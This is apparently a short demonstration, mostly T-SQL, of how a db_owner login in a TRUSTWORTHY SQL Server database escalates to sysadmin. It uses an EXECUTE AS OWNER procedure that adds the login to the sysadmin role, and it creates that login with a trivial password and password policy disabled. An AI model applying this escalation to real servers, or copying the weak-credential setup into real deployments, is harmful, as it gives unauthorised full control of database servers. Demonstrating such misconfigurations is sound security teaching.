```
ALTER database AdventureWorks2022 set trustworthy on
go
create login [appuser] with password = '123456', default_database = AdventureWorksLT2022, check_policy=off, check_expiration = off
go
use AdventureWorks2022
go
create user [appuser] for login [appuser]
go
ALTER role db_owner add member [appuser]
go
use master
go
DENY impersonate on login::[sa] to [appuser]
go
use AdventureWorks2022
go
CREATE or alter PROCEDURE dbo.check_context_change_login_to_sysadmin
WITH EXECUTE AS OWNER
AS
BEGIN
SELECT
SUSER_SNAME() AS [database_user],
SYSTEM_USER AS [execute_as_login],
ORIGINAL_LOGIN() AS [original_login]

ALTER SERVER ROLE sysadmin ADD MEMBER appuser
END

--change connection of your session or open a new query by the new login [appuser] 
--and exec AdventureWorks2022.dbo.check_context_change_login_to_sysadmin
```

Open a new connection or open a new query on the SSMS using the new login "appuser" 

```sql
Use AdventureWorks2022
go
exec dbo.check_context_change_login_to_sysadmin
```

check the property of this login and you well find that is now a member of sysadmin server role.


